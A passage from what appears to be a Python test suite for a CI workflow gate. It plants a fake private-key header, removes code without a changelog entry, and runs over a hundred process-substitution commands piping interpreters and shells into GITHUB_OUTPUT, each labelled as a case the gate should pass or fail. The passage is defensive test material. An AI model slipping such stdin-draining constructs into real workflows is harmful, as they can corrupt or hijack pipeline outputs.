    git(naik2907a, "add", "-A")
    git(naik2907a, "commit", "-qm", "sentuh sumber tanpa changelog")
    rc, out = jalan(naik2907a,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("sumber berubah tanpa CHANGELOG: gerbang gagal "
            "(Audit 2907)",
            rc != 0 and rc != 124 and "CHANGELOG" in out)
    shutil.rmtree(naik2907a, ignore_errors=True)

    naik2907b = klon(tmp, "naik2907b")
    berkas_memo = None
    for akar_b, _, berkas_b in os.walk(
            os.path.join(naik2907b, "app", "src", "main", "java")):
        if "MemoVersiCocok.java" in berkas_b:
            berkas_memo = os.path.join(akar_b, "MemoVersiCocok.java")
    assert berkas_memo, "MemoVersiCocok.java tak ditemukan"
    with open(berkas_memo, encoding="utf-8") as f:
        baris_memo = f.read().splitlines(keepends=True)
    awal_m = next(i for i, l in enumerate(baris_memo)
                  if "boolean cocokTahap1(" in l)
    akhir_m = next(i for i in range(awal_m + 1, len(baris_memo))
                   if baris_memo[i].rstrip() == "    }")
    with open(berkas_memo, "w", encoding="utf-8") as f:
        f.write("".join(baris_memo[:awal_m]
                        + baris_memo[akhir_m + 1:]))
    berkas_cl = os.path.join(naik2907b, "CHANGELOG.md")
    with open(berkas_cl, encoding="utf-8") as f:
        isi_cl = f.read()
    with open(berkas_cl, "w", encoding="utf-8") as f:
        f.write(isi_cl + "\n")
    git(naik2907b, "add", "-A")
    git(naik2907b, "commit", "-qm", "hapus metode tanpa catatan")
    rc, out = jalan(naik2907b,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("metode terhapus tanpa bekas-hapusan: gerbang "
            "gagal (Audit 2907)",
            rc != 0 and rc != 124 and "bekas" in out.lower())
    shutil.rmtree(naik2907b, ignore_errors=True)

    pohon2900 = klon(tmp, "pohon2900")
    kepala = "-----BEGIN RSA " + "PRIVATE" + " KEY-----"
    with open(os.path.join(pohon2900, "kunci-bocor.txt"),
              "w", encoding="utf-8") as f:
        f.write(kepala + "\n")
    git(pohon2900, "add", "-A")
    git(pohon2900, "commit", "-qm", "tanam kunci uji")
    with open(os.path.join(pohon2900, "sepele.txt"),
              "w", encoding="utf-8") as f:
        f.write("sepele\n")
    git(pohon2900, "add", "-A")
    git(pohon2900, "commit", "-qm", "commit sepele")
    rc, out = jalan(pohon2900,
                    [sys.executable, GERBANG, "--semua"])
    periksa("header kunci ter-commit lama: --semua gagal "
            "(Audit 2900)",
            rc != 0 and rc != 124 and "kunci" in out)
    shutil.rmtree(pohon2900, ignore_errors=True)

    selaras2 = klon(tmp, "selaras2")
    berkas_cw2 = os.path.join(
        selaras2, ".github", "workflows", "cek-wajib.yml")
    with open(berkas_cw2, encoding="utf-8") as f:
        isi_cw2 = f.read()
    isi_cw2b = isi_cw2.replace("|.editorconfig", "", 1)
    assert isi_cw2b != isi_cw2, "racun selaras2 tidak menembak"
    with open(berkas_cw2, "w", encoding="utf-8") as f:
        f.write(isi_cw2b)
    rc, out = jalan(selaras2,
                    [sys.executable, GERBANG, "--hanya-workflow"])
    periksa("daftar case cek-wajib kurang satu: gerbang gagal "
            "(Audit 3028)",
            rc != 0 and rc != 124 and "cek-wajib" in out)
    shutil.rmtree(selaras2, ignore_errors=True)

def _bagian_akhir(tmp):
    skenario_substitusi(tmp, 'sub716',
                        '> >(openssl sha256 -list; cat >> "$GITHUB_OUTPUT")',
                        'openssl sha256 -list: gerbang lolos (Audit 1583)', True)

    skenario_substitusi(tmp, 'sub717',
                        '> >(gpg --batch --cert-notation nama@uji=nilai --clearsign; cat >> "$GITHUB_OUTPUT")',
                        'gpg --cert-notation di substitusi proses: gerbang gagal (Audit 1587)', False)

    skenario_substitusi(tmp, 'sub718',
                        '> >(gpg --batch -N nama@uji=nilai --clearsign; cat >> "$GITHUB_OUTPUT")',
                        'gpg -N di substitusi proses: gerbang gagal (Audit 1588)', False)

    skenario_substitusi(tmp, 'sub719',
                        '> >(gpg --remote-user Uji91 -r Uji91 -e; cat >> "$GITHUB_OUTPUT")',
                        'gpg --remote-user di substitusi proses: gerbang gagal (Audit 1589)', False)

    skenario_substitusi(tmp, 'sub720',
                        '> >(gpg --batch --ungroup grupuji --clearsign; cat >> "$GITHUB_OUTPUT")',
                        'gpg --ungroup di substitusi proses: gerbang gagal (Audit 1590)', False)

    skenario_substitusi(tmp, 'sub721',
                        '> >(gpg --batch --options --clearsign; cat >> "$GITHUB_OUTPUT")',
                        'gpg --options --clearsign (modus tertelan nilai): gerbang lolos (Audit 1591)', True)

    skenario_substitusi(tmp, 'sub722',
                        '> >(gawk \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'varian GNU awk gawk di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub723',
                        '> >(gawk \'{print}\' data.txt; cat >> "$GITHUB_OUTPUT")',
                        'gawk beroperand berkas data: gerbang lolos (Audit 1638)', True)

    skenario_substitusi(tmp, 'sub724',
                        '> >(pgawk \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'varian GNU awk pgawk di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub725',
                        '> >(igawk \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'varian GNU awk igawk di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub726',
                        '> >(gpg2 --encrypt-to Uji92 -r Uji92 -e; cat >> "$GITHUB_OUTPUT")',
                        'gpg2 dinilai sama dengan gpg di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub727',
                        '> >(zstd; cat >> "$GITHUB_OUTPUT")',
                        'kompresor zstd tanpa operand di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub728',
                        '> >(zstd berkas.bin; cat >> "$GITHUB_OUTPUT")',
                        'zstd beroperand berkas: gerbang lolos (Audit 1638)', True)

    skenario_substitusi(tmp, 'sub729',
                        '> >(pigz; cat >> "$GITHUB_OUTPUT")',
                        'kompresor pigz tanpa operand di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub730',
                        '> >(ruby; cat >> "$GITHUB_OUTPUT")',
                        'interpreter ruby tanpa skrip di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub731',
                        '> >(ruby skrip.rb; cat >> "$GITHUB_OUTPUT")',
                        'ruby beroperand berkas skrip: gerbang lolos (Audit 1638)', True)

    skenario_substitusi(tmp, 'sub732',
                        '> >(php; cat >> "$GITHUB_OUTPUT")',
                        'interpreter php tanpa skrip di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub733',
                        '> >(lua; cat >> "$GITHUB_OUTPUT")',
                        'interpreter lua tanpa skrip di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub734',
                        '> >(ash; cat >> "$GITHUB_OUTPUT")',
                        'shell ash tanpa skrip di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub735',
                        '> >(ksh; cat >> "$GITHUB_OUTPUT")',
                        'shell ksh tanpa skrip di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub736',
                        '> >(fish; cat >> "$GITHUB_OUTPUT")',
                        'shell fish tanpa skrip di substitusi proses: penguras — gerbang gagal (Audit 1638)', False)

    skenario_substitusi(tmp, 'sub737',
                        '> >(gpgv --keyring keyring.gpg; cat >> "$GITHUB_OUTPUT")',
                        'gpgv tanpa operand data di substitusi proses: penguras — gerbang gagal (Audit 1639)', False)

    skenario_substitusi(tmp, 'sub738',
                        '> >(gpgv data.sig; cat >> "$GITHUB_OUTPUT")',
                        'gpgv beroperand berkas data: gerbang lolos (Audit 1639)', True)

    skenario_substitusi(tmp, 'sub739',
                        '> >(gawk -i inplace \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'gawk -i bernilai GNU di substitusi proses: penguras — gerbang gagal (Audit 1640)', False)

    skenario_substitusi(tmp, 'sub740',
                        '> >(gawk -l ext \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'gawk -l bernilai GNU di substitusi proses: penguras — gerbang gagal (Audit 1640)', False)

    skenario_substitusi(tmp, 'sub741',
                        '> >(ruby -I lib; cat >> "$GITHUB_OUTPUT")',
                        'ruby -I bernilai di substitusi proses: penguras — gerbang gagal (Audit 1641)', False)

    skenario_substitusi(tmp, 'sub742',
                        '> >(php -d x=y; cat >> "$GITHUB_OUTPUT")',
                        'php -d bernilai di substitusi proses: penguras — gerbang gagal (Audit 1641)', False)

    skenario_substitusi(tmp, 'sub743',
                        '> >(lua -l lib; cat >> "$GITHUB_OUTPUT")',
                        'lua -l bernilai di substitusi proses: penguras — gerbang gagal (Audit 1641)', False)

    skenario_substitusi(tmp, 'sub744',
                        '> >(ruby -I lib skrip.rb; cat >> "$GITHUB_OUTPUT")',
                        'ruby -I bernilai + berkas skrip: gerbang lolos (Audit 1641)', True)

    skenario_substitusi(tmp, 'sub745',
                        '> >(zstd -M 512MB; cat >> "$GITHUB_OUTPUT")',
                        'zstd -M bernilai di substitusi proses: penguras — gerbang gagal (Audit 1642)', False)

    skenario_substitusi(tmp, 'sub746',
                        '> >(zstd --format gzip; cat >> "$GITHUB_OUTPUT")',
                        'zstd --format bernilai di substitusi proses: penguras — gerbang gagal (Audit 1642)', False)

    skenario_substitusi(tmp, 'sub747',
                        '> >(zstdmt; cat >> "$GITHUB_OUTPUT")',
                        'varian zstdmt tanpa operand di substitusi proses: penguras — gerbang gagal (Audit 1642)', False)

    skenario_substitusi(tmp, 'sub748',
                        '> >(zstdgrep pola; cat >> "$GITHUB_OUTPUT")',
                        'zstdgrep tanpa operand berkas di substitusi proses: penguras — gerbang gagal (Audit 1642)', False)

    skenario_substitusi(tmp, 'sub749',
                        '> >(zstdgrep pola berkas.zst; cat >> "$GITHUB_OUTPUT")',
                        'zstdgrep beroperand berkas: gerbang lolos (Audit 1642)', True)

    skenario_substitusi(tmp, 'sub750',
                        '> >(gpgv --weak-digest SHA1; cat >> "$GITHUB_OUTPUT")',
                        'gpgv --weak-digest bernilai di substitusi proses: penguras — gerbang gagal (Audit 1648)', False)

    skenario_substitusi(tmp, 'sub751',
                        '> >(gpgv --output hasil; cat >> "$GITHUB_OUTPUT")',
                        'gpgv --output bernilai di substitusi proses: penguras — gerbang gagal (Audit 1648)', False)

    skenario_substitusi(tmp, 'sub752',
                        '> >(gpgv data.sig -; cat >> "$GITHUB_OUTPUT")',
                        "gpgv sigfile + operand '-' di substitusi proses: data dari stdin, penguras — gerbang gagal (Audit 1649)", False)

    skenario_substitusi(tmp, 'sub753',
                        '> >(gpgv data.sig data.txt; cat >> "$GITHUB_OUTPUT")',
                        'gpgv dua operand berkas: gerbang lolos (Audit 1649)', True)

    skenario_substitusi(tmp, 'sub754',
                        '> >(ruby -C dir; cat >> "$GITHUB_OUTPUT")',
                        'ruby -C bernilai di substitusi proses: penguras — gerbang gagal (Audit 1650)', False)

    skenario_substitusi(tmp, 'sub755',
                        '> >(ruby -E UTF-8; cat >> "$GITHUB_OUTPUT")',
                        'ruby -E bernilai di substitusi proses: penguras — gerbang gagal (Audit 1650)', False)

    skenario_substitusi(tmp, 'sub756',
                        '> >(php -z ext.so; cat >> "$GITHUB_OUTPUT")',
                        'php -z bernilai di substitusi proses: penguras — gerbang gagal (Audit 1651)', False)

    skenario_substitusi(tmp, 'sub757',
                        '> >(php -R \'echo 1;\'; cat >> "$GITHUB_OUTPUT")',
                        'php -R pemroses baris di substitusi proses: penguras — gerbang gagal (Audit 1651)', False)

    skenario_substitusi(tmp, 'sub758',
                        '> >(dgawk -f prog.awk; cat >> "$GITHUB_OUTPUT")',
                        'dgawk debugger di substitusi proses: perintah dari stdin, penguras — gerbang gagal (Audit 1652)', False)

    skenario_substitusi(tmp, 'sub759',
                        '> >(dgawk -f prog.awk data.txt; cat >> "$GITHUB_OUTPUT")',
                        'dgawk beroperand berkas tetap membaca perintah debug dari stdin: penguras — gerbang gagal (Audit 1652)', False)

    skenario_substitusi(tmp, 'sub760',
                        '> >(ruby3.2 -I lib; cat >> "$GITHUB_OUTPUT")',
                        'ruby berversi -I bernilai di substitusi proses: penguras — gerbang gagal (Audit 1653)', False)

    skenario_substitusi(tmp, 'sub761',
                        '> >(php8.2 -d x=y; cat >> "$GITHUB_OUTPUT")',
                        'php berversi -d bernilai di substitusi proses: penguras — gerbang gagal (Audit 1653)', False)

    skenario_substitusi(tmp, 'sub762',
                        '> >(lua5.4 -l lib; cat >> "$GITHUB_OUTPUT")',
                        'lua berversi -l bernilai di substitusi proses: penguras — gerbang gagal (Audit 1653)', False)

    skenario_substitusi(tmp, 'sub763',
                        '> >(gpgv --debug all; cat >> "$GITHUB_OUTPUT")',
                        'gpgv --debug bernilai di substitusi proses: penguras — gerbang gagal (Audit 1658)', False)

    skenario_substitusi(tmp, 'sub764',
                        '> >(gpgv --assert-pubkey-algo eddsa; cat >> "$GITHUB_OUTPUT")',
                        'gpgv --assert-pubkey-algo bernilai di substitusi proses: penguras — gerbang gagal (Audit 1658)', False)

    skenario_substitusi(tmp, 'sub765',
                        '> >(gpgv - data.txt; cat >> "$GITHUB_OUTPUT")',
                        "gpgv '-' tanda tangan dari stdin di substitusi proses: penguras — gerbang gagal (Audit 1659)", False)

    skenario_substitusi(tmp, 'sub766',
                        '> >(luajit -l lib; cat >> "$GITHUB_OUTPUT")',
                        'luajit -l bernilai di substitusi proses: penguras — gerbang gagal (Audit 1660)', False)

    skenario_substitusi(tmp, 'sub767',
                        '> >(luajit skrip.lua; cat >> "$GITHUB_OUTPUT")',
                        'luajit beroperand skrip: gerbang lolos (Audit 1660)', True)

    skenario_substitusi(tmp, 'sub768',
                        '> >(ruby -W skrip.rb; cat >> "$GITHUB_OUTPUT")',
                        'ruby -W token terpisah adalah berkas skrip: gerbang lolos (Audit 1661)', True)

    skenario_substitusi(tmp, 'sub769',
                        '> >(lua -W skrip.lua; cat >> "$GITHUB_OUTPUT")',
                        'lua -W bendera, token terpisah berkas skrip: gerbang lolos (Audit 1661)', True)

    skenario_substitusi(tmp, 'sub770',
                        '> >(gpgv sig - data; cat >> "$GITHUB_OUTPUT")',
                        "gpgv tiga operand dengan '-' kedua di substitusi proses: penguras — gerbang gagal (Audit 1671)", False)

    skenario_substitusi(tmp, 'sub771',
                        '> >(gpgv sig data ekstra; cat >> "$GITHUB_OUTPUT")',
                        'gpgv tiga operand berkas: gerbang lolos (Audit 1671)', True)

    skenario_substitusi(tmp, 'sub772',
                        '> >(luajit -j dump; cat >> "$GITHUB_OUTPUT")',
                        'luajit -j bernilai terpisah di substitusi proses: penguras — gerbang gagal (Audit 1672)', False)

    skenario_substitusi(tmp, 'sub773',
                        '> >(lua -j dump; cat >> "$GITHUB_OUTPUT")',
                        'lua tak punya -j, token berikutnya berkas skrip: gerbang lolos (Audit 1672)', True)

    skenario_substitusi(tmp, 'sub774',
                        '> >(luajit -b; cat >> "$GITHUB_OUTPUT")',
                        'luajit -b telanjang usage lalu keluar: gerbang lolos (Audit 1673)', True)

    skenario_substitusi(tmp, 'sub775',
                        '> >(luajit -b -l skrip.lua; cat >> "$GITHUB_OUTPUT")',
                        'luajit -b -l melist berkas, bukan stdin: gerbang lolos (Audit 1673)', True)

    skenario_substitusi(tmp, 'sub776',
                        '> >(luajit -b - out; cat >> "$GITHUB_OUTPUT")',
                        "luajit -b masukan '-' membaca stdin: penguras — gerbang gagal (Audit 1673)", False)

    skenario_substitusi(tmp, 'sub777',
                        '> >(python3 -Wignore skrip.py; cat >> "$GITHUB_OUTPUT")',
                        'python -Wignore nilai menempel, bukan bundel: gerbang lolos (Audit 1674)', True)

    skenario_substitusi(tmp, 'sub778',
                        '> >(gpgv --warranty; cat >> "$GITHUB_OUTPUT")',
                        'gpgv --warranty meta cetak lalu keluar: gerbang lolos (Audit 1675)', True)

    skenario_substitusi(tmp, 'sub779',
                        '> >(gpgv sig data -; cat >> "$GITHUB_OUTPUT")',
                        "gpgv konkatenasi '-' operand ketiga di substitusi proses: penguras — gerbang gagal (Audit 1688)", False)

    skenario_substitusi(tmp, 'sub780',
                        '> >(gpgv sig data e1; cat >> "$GITHUB_OUTPUT")',
                        "gpgv tiga operand berkas tanpa '-': gerbang lolos (Audit 1688)", True)

    skenario_substitusi(tmp, 'sub781',
                        '> >(gpgv --enable-special-filenames sig -&0; cat >> "$GITHUB_OUTPUT")',
                        'gpgv nama khusus -&0 membaca fd 0 di substitusi proses: penguras — gerbang gagal (Audit 1689)', False)

    skenario_substitusi(tmp, 'sub782',
                        '> >(gpgv -o --warranty sig -; cat >> "$GITHUB_OUTPUT")',
                        "gpgv --warranty sebagai NILAI -o bukan meta; '-' menguras: gerbang gagal (Audit 1690)", False)

    skenario_substitusi(tmp, 'sub783',
                        '> >(gpgv --dump-option-table; cat >> "$GITHUB_OUTPUT")',
                        'gpgv --dump-option-table meta cetak lalu keluar: gerbang lolos (Audit 1691)', True)

    skenario_substitusi(tmp, 'sub784',
                        '> >(python3 -sWignore skrip.py; cat >> "$GITHUB_OUTPUT")',
                        'python -Wignore di tengah bundel adalah nilai, bukan bendera: gerbang lolos (Audit 1692)', True)

    skenario_substitusi(tmp, 'sub785',
                        '> >(python3 -i -m calendar; cat >> "$GITHUB_OUTPUT")',
                        'python -i -m modul: REPL sesudah modul menguras — gerbang gagal (Audit 1693)', False)

    skenario_substitusi(tmp, 'sub786',
                        '> >(python3 -Z; cat >> "$GITHUB_OUTPUT")',
                        'python opsi satu huruf tak dikenal galat lalu keluar: gerbang lolos (Audit 1694)', True)

    skenario_substitusi(tmp, 'sub787',
                        '> >(python3 --bogus; cat >> "$GITHUB_OUTPUT")',
                        'python opsi panjang tak dikenal galat lalu keluar: gerbang lolos (Audit 1694)', True)

    skenario_substitusi(tmp, 'sub788',
                        '> >(lua -b; cat >> "$GITHUB_OUTPUT")',
                        'lua opsi tak dikenal usage lalu keluar: gerbang lolos (Audit 1697)', True)

    skenario_substitusi(tmp, 'sub789',
                        '> >(python3 --version; cat >> "$GITHUB_OUTPUT")',
                        'python --version cetak lalu keluar: gerbang lolos (Audit 1705)', True)

    skenario_substitusi(tmp, 'sub790',
                        '> >(python3 -q; cat >> "$GITHUB_OUTPUT")',
                        'python -q sah dan membaca program dari stdin: penguras — gerbang gagal (Audit 1706)', False)

    skenario_substitusi(tmp, 'sub791',
                        '> >(python3 --check-hash-based-pycs default; cat >> "$GITHUB_OUTPUT")',
                        'python --check-hash-based-pycs bernilai spasi; tanpa skrip membaca stdin: gerbang gagal (Audit 1707)', False)

    skenario_substitusi(tmp, 'sub792',
                        '> >(python3 --check-hash-based-pycs=default; cat >> "$GITHUB_OUTPUT")',
                        'python --check-hash-based-pycs bentuk = ditolak build ini: gerbang lolos (Audit 1707)', True)

    skenario_substitusi(tmp, 'sub793',
                        '> >(python3 -W; cat >> "$GITHUB_OUTPUT")',
                        'python -W menggantung galat lalu keluar: gerbang lolos (Audit 1708)', True)

    skenario_substitusi(tmp, 'sub794',
                        '> >(python3 -sW skrip.py; cat >> "$GITHUB_OUTPUT")',
                        'python -sW menelan skrip.py sebagai nilai -W lalu membaca stdin: gerbang gagal (Audit 1708)', False)

    skenario_substitusi(tmp, 'sub795',
                        '> >(gpgv gab.sig -- -; cat >> "$GITHUB_OUTPUT")',
                        "gpgv '--' sesudah operand adalah nama berkas harfiah, galat tanpa membaca: gerbang lolos (Audit 1709)", True)

    skenario_substitusi(tmp, 'sub796',
                        '> >(gpgv --bogus gab.sig -; cat >> "$GITHUB_OUTPUT")',
                        'gpgv opsi panjang tak dikenal invalid option lalu keluar: gerbang lolos (Audit 1710)', True)

    skenario_substitusi(tmp, 'sub797',
                        '> >(node --bogus; cat >> "$GITHUB_OUTPUT")',
                        'node opsi tak dikenal bad option lalu keluar: gerbang lolos (Audit 1711)', True)

    skenario_substitusi(tmp, 'sub798',
                        '> >(node --version; cat >> "$GITHUB_OUTPUT")',
                        'node --version cetak lalu keluar: gerbang lolos (Audit 1712)', True)

    skenario_substitusi(tmp, 'sub799',
                        '> >(lua -e; cat >> "$GITHUB_OUTPUT")',
                        'lua -e menggantung needs argument lalu keluar: gerbang lolos (Audit 1713)', True)

    skenario_substitusi(tmp, 'sub800',
                        '> >(ruby -Z; cat >> "$GITHUB_OUTPUT")',
                        'ruby opsi tak dikenal galat lalu keluar: gerbang lolos (Audit 1714)', True)

    skenario_substitusi(tmp, 'sub801',
                        '> >(python3 -hi; cat >> "$GITHUB_OUTPUT")',
                        'python -hi di bundel: bantuan lalu keluar - gerbang lolos (Audit 1719)', True)

    skenario_substitusi(tmp, 'sub802',
                        '> >(python3 --check-hash-based-pycs; cat >> "$GITHUB_OUTPUT")',
                        'python --check-hash-based-pycs gantung: galat lalu keluar - gerbang lolos (Audit 1720)', True)

    skenario_substitusi(tmp, 'sub803',
                        '> >(node --title judul; cat >> "$GITHUB_OUTPUT")',
                        'node --title menelan nilai lalu node membaca REPL dari stdin: penguras - gerbang gagal (Audit 1721)', False)

    skenario_substitusi(tmp, 'sub804',
                        '> >(node --title; cat >> "$GITHUB_OUTPUT")',
                        'node --title gantung: galat lalu keluar - gerbang lolos (Audit 1721)', True)

    skenario_substitusi(tmp, 'sub805',
                        '> >(node -r; cat >> "$GITHUB_OUTPUT")',
                        'node -r gantung: galat lalu keluar - gerbang lolos (Audit 1722)', True)

    skenario_substitusi(tmp, 'sub806',
                        '> >(php -t; cat >> "$GITHUB_OUTPUT")',
                        'php -t gantung: galat lalu keluar - gerbang lolos (Audit 1723)', True)

    skenario_substitusi(tmp, 'sub807',
                        '> >(php -t /srv/www; cat >> "$GITHUB_OUTPUT")',
                        'php -t menelan docroot lalu membaca kode dari stdin: penguras - gerbang gagal (Audit 1723)', False)

    skenario_substitusi(tmp, 'sub808',
                        '> >(ruby -0; cat >> "$GITHUB_OUTPUT")',
                        'ruby -0 opsi sah; ruby telanjang membaca program dari stdin: penguras - gerbang gagal (Audit 1724)', False)

    skenario_substitusi(tmp, 'sub809',
                        '> >(lua -e x; cat >> "$GITHUB_OUTPUT")',
                        'lua -e tanpa skrip: aksi jalan lalu keluar - gerbang lolos (Audit 1725)', True)

    skenario_substitusi(tmp, 'sub810',
                        '> >(lua -v; cat >> "$GITHUB_OUTPUT")',
                        'lua -v telanjang: cetak versi lalu keluar - gerbang lolos (Audit 1726)', True)

    skenario_substitusi(tmp, 'sub811',
                        '> >(bun -; cat >> "$GITHUB_OUTPUT")',
                        'bun - menjalankan skrip dari stdin: penguras - gerbang gagal (Audit 1732)', False)

    skenario_substitusi(tmp, 'sub812',
                        '> >(bun run -; cat >> "$GITHUB_OUTPUT")',
                        'bun run - menjalankan skrip dari stdin: penguras - gerbang gagal (Audit 1732)', False)

    skenario_substitusi(tmp, 'sub813',
                        '> >(sftp -b - host; cat >> "$GITHUB_OUTPUT")',
                        'sftp -b - membaca batch dari stdin: penguras - gerbang gagal (Audit 1734)', False)

    skenario_substitusi(tmp, 'sub814',
                        '> >(sftp -b batch.txt host; cat >> "$GITHUB_OUTPUT")',
                        'sftp -b berkas membaca batch dari berkas: gerbang lolos (Audit 1734)', True)

    skenario_substitusi(tmp, 'sub815',
                        '> >(pwsh -File -; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -File - mengeksekusi stdin sebagai perintah: penguras - gerbang gagal (Audit 1735)', False)

    skenario_substitusi(tmp, 'sub816',
                        '> >(pwsh -Command x; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -Command string mengeksekusi string lalu keluar: gerbang lolos (Audit 1735)', True)

    skenario_substitusi(tmp, 'sub817',
                        '> >(wish; cat >> "$GITHUB_OUTPUT")',
                        'wish telanjang membaca perintah dari stdin: penguras - gerbang gagal (Audit 1736)', False)

    skenario_substitusi(tmp, 'sub818',
                        '> >(wish skrip.tcl; cat >> "$GITHUB_OUTPUT")',
                        'wish dengan berkas skrip tidak membaca stdin: gerbang lolos (Audit 1736)', True)

    skenario_substitusi(tmp, 'sub819',
                        '> >(mksh; cat >> "$GITHUB_OUTPUT")',
                        'mksh telanjang membaca perintah dari stdin: penguras - gerbang gagal (Audit 1737)', False)

    skenario_substitusi(tmp, 'sub820',
                        '> >(tcsh skrip.sh; cat >> "$GITHUB_OUTPUT")',
                        'tcsh dengan berkas skrip tidak membaca stdin: gerbang lolos (Audit 1737)', True)

    skenario_substitusi(tmp, 'sub821',
                        '> >(busybox sh; cat >> "$GITHUB_OUTPUT")',
                        'busybox sh dinilai sebagai applet sh yang membaca stdin: penguras - gerbang gagal (Audit 1738)', False)

    skenario_substitusi(tmp, 'sub822',
                        '> >(busybox ls; cat >> "$GITHUB_OUTPUT")',
                        'busybox ls dinilai sebagai applet ls yang tidak membaca stdin: gerbang lolos (Audit 1738)', True)

    skenario_substitusi(tmp, 'sub823',
                        '> >(busybox timeout 5 cat; cat >> "$GITHUB_OUTPUT")',
                        'busybox timeout: applet pembungkus dikupas tahap yang sama, cat membaca stdin - gerbang gagal (Audit 1739)', False)

    skenario_substitusi(tmp, 'sub825',
                        '> >(pwsh -File skrip.ps1 -NoExit; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -NoExit sesudah -File berkas: host tetap interaktif membaca stdin - gerbang gagal (Audit 1740)', False)

    skenario_substitusi(tmp, 'sub826',
                        '> >(pwsh -File skrip.ps1; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -File berkas tanpa -NoExit: jalankan skrip lalu keluar - gerbang lolos (Audit 1740)', True)

    skenario_substitusi(tmp, 'sub827',
                        '> >(busybox X=1 cat; cat >> "$GITHUB_OUTPUT")',
                        'penetapan di posisi applet busybox adalah nama applet tak dikenal: gerbang lolos (Audit 1743)', True)

    skenario_substitusi(tmp, 'sub828',
                        '> >(busybox env X=1 cat; cat >> "$GITHUB_OUTPUT")',
                        'env di posisi applet memulihkan wilayah penetapan, cat membaca stdin: gerbang gagal (Audit 1743)', False)

    skenario_substitusi(tmp, 'sub829',
                        '> >(pwsh -File x -Command -; cat >> "$GITHUB_OUTPUT")',
                        'aksi kedua pwsh membuat host menolak gabungan -File/-Command: gerbang lolos (Audit 1744)', True)

    skenario_substitusi(tmp, 'sub830',
                        '> >(pwsh -Command -; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -Command - mengeksekusi stdin: gerbang gagal (Audit 1744)', False)

    skenario_substitusi(tmp, 'sub831',
                        '> >(pwsh -WorkingDirectory /tmp; cat >> "$GITHUB_OUTPUT")',
                        'nilai opsi bernilai asing pwsh bukan naskah; tanpa aksi pwsh interaktif membaca stdin: gerbang gagal (Audit 1745)', False)

    skenario_substitusi(tmp, 'sub832',
                        '> >(pwsh -EncodedCommand aGVjaG8=; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -EncodedCommand mengeksekusi string lalu keluar: gerbang lolos (Audit 1745)', True)

    skenario_substitusi(tmp, 'sub833',
                        '> >(bc berkas.bc; cat >> "$GITHUB_OUTPUT")',
                        'bc membaca stdin sesudah berkas operand: gerbang gagal (Audit 1748)', False)

    skenario_substitusi(tmp, 'sub834',
                        '> >(bc --version; cat >> "$GITHUB_OUTPUT")',
                        'bc --version cetak versi lalu keluar: gerbang lolos (Audit 1748)', True)

    skenario_substitusi(tmp, 'sub835',
                        '> >(dc; cat >> "$GITHUB_OUTPUT")',
                        'dc telanjang membaca perintah dari stdin: gerbang gagal (Audit 1749)', False)

    skenario_substitusi(tmp, 'sub836',
                        '> >(dc berkas.dc; cat >> "$GITHUB_OUTPUT")',
                        'dc dengan berkas operand membaca berkas itu: gerbang lolos (Audit 1749)', True)

    skenario_substitusi(tmp, 'sub837',
                        '> >(ed berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'perintah ed selalu dari stdin walau beroperand berkas: gerbang gagal (Audit 1750)', False)

    skenario_substitusi(tmp, 'sub838',
                        '> >(ed --version; cat >> "$GITHUB_OUTPUT")',
                        'ed --version cetak versi lalu keluar: gerbang lolos (Audit 1750)', True)

    skenario_substitusi(tmp, 'sub839',
                        '> >(dc -f -; cat >> "$GITHUB_OUTPUT")',
                        'berkas skrip dc adalah stdin lewat -f -: gerbang gagal (Audit 1751)', False)

    skenario_substitusi(tmp, 'sub840',
                        '> >(dc -f berkas.dc; cat >> "$GITHUB_OUTPUT")',
                        'dc -f berkas membaca skrip dari berkas itu: gerbang lolos (Audit 1751)', True)

    skenario_substitusi(tmp, 'sub841',
                        '> >(pwsh -Version; cat >> "$GITHUB_OUTPUT")',
                        'pwsh -Version cetak versi lalu keluar: gerbang lolos (Audit 1752)', True)

    skenario_substitusi(tmp, 'sub842',
                        '> >(pwsh -Version -NoExit; cat >> "$GITHUB_OUTPUT")',
                        'argumen sesudah -Version pwsh diabaikan host: gerbang lolos (Audit 1752)', True)

    skenario_substitusi(tmp, 'sub843',
                        '> >(powershell -Version 5.1; cat >> "$GITHUB_OUTPUT")',
                        'powershell -Version memilih mesin lalu interaktif membaca stdin: gerbang gagal (Audit 1753)', False)

    skenario_substitusi(tmp, 'sub844',
                        '> >(powershell -Version 5.1 -File x; cat >> "$GITHUB_OUTPUT")',
                        'powershell -Version lalu -File berkas menjalankan berkas itu: gerbang lolos (Audit 1753)', True)

    skenario_substitusi(tmp, 'sub845',
                        '> >(gpg --decrypt -; cat >> "$GITHUB_OUTPUT")',
                        'operand - pada modus kripto gpg adalah stdin: gerbang gagal (Audit 1756)', False)

    skenario_substitusi(tmp, 'sub846',
                        '> >(gpg --decrypt berkas.gpg; cat >> "$GITHUB_OUTPUT")',
